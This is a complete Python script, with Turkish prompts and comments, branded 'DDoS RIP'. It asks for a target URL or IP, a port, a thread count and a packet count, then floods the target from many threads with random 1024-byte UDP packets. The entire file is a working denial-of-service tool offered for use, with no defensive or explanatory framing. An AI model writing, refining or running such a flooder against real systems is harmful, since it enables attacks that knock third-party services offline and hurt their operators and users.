import socket
import threading
import os
import time
import sys

# Renkler
G = "\033[92m" # Yeşil
R = "\033[91m" # Kırmızı
Y = "\033[93m" # Sarı
B = "\033[94m" # Mavi
W = "\033[0m"  # Beyaz

# --- MOON FIX: GLOBAL SAYAÇ VE KİLİT ---
total_sent = 0
counter_lock = threading.Lock()

def banner():
    os.system('clear')
    print(R)
    # Big ASCII Fontu (Termux'ta figlet yüklü olmalıdır)
    os.system("figlet -f big 'DDoS RIP'")
    print(f"{W}======================================")
    print(f"{G}      CREATED BY : QWEQYXX  | MOON     {W}")
    print(f"======================================\n")

def attack(target_url, target_ip, target_port, max_packets, delay_speed):
    global total_sent
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    bytes_data = os.urandom(1024)

    while True:
        # Kilit mekanizması ile sayacı güvenli arttır
        with counter_lock:
            if total_sent >= max_packets:
                break
            total_sent += 1
            current_count = total_sent
        
        try:
            sock.sendto(bytes_data, (target_ip, target_port))
            # Doğru sıralı çıktı
            print(f"{G}{current_count}.DDoS Gönderildi ! —> {target_url}{W}")
            
            # Yavaşlatma ayarı (Saniye cinsinden)
            time.sleep(delay_speed) 
        except:
            break

def main():
    global total_sent
    while True:
        banner()
        total_sent = 0 # Her yeni saldırıda sayacı sıfırla
        
        try:
            full_url = input(f"{B}Hedef url/ıp yazınız: {W}")
            # Domain temizleme
            target_domain = full_url.replace("https://", "").replace("http://", "").split("/")[0]
            target_ip = socket.gethostbyname(target_domain)
            target_port = int(input(f"{B}port yazınız: {W}"))
            turbo = int(input(f"{B}thread (turbo) yazınız: {W}"))
            max_ddos = int(input(f"{B}Atılacak DDoS Sayısı: {W}"))
            
            # Hız Ayarı: 0.1 = Saniyede 10 paket (Thread başına)
            # Yavaş ve izlenebilir akış için 0.05 - 0.1 arası idealdir.
            speed = 0.08 
            
        except Exception as e:
            print(f"{R}[!] Hatalı giriş: {e}{W}")
            time.sleep(2)
            continue

        banner()
        print(f"{Y}Hedef: {full_url}{W}")
        print(f"{Y}Port: {target_port}{W}")
        print(f"{Y}(thread) turbo: {turbo}{W}")
        print(f"{Y}Atılacak DDoS Sayısı: {max_ddos}{W}")
        print(f"\n{B}Çıkış için {R}'q'{B} tuşuna, Tekrar ayarlamak için {R}'t'{B} tuşuna,{W}")
        print(f"{G}Saldırıyı Başlatmak için 'Enter' Tuşuna Basınız.{W}")
        
        choice = input("\nKomut > ").lower()

        if choice == 'q':
            print(f"{R}Çıkış yapılıyor...{W}")
            sys.exit()
        elif choice == 't':
            continue
        else:
            print(f"\n{R}[!] MOON EMRIYLE SALDIRI BAŞLATILDI...{W}\n")
            
            threads_list = []
            for i in range(turbo):
                # Thread'leri başlat
                t = threading.Thread(target=attack, args=(full_url, target_ip, target_port, max_ddos, speed))
                t.daemon = True # Ana program kapanınca thread'ler de kapansın
                t.start()
                threads_list.append(t)
            
            # Thread'lerin bitmesini bekle
            for t in threads_list:
                t.join()
                
            print(f"\n{G}[+] İşlem Tamamlandı. Toplam {total_sent} paket iletildi.{W}")
            input("\nMenüye dönmek için Enter'a basın...")

if __name__ == "__main__":
    main()
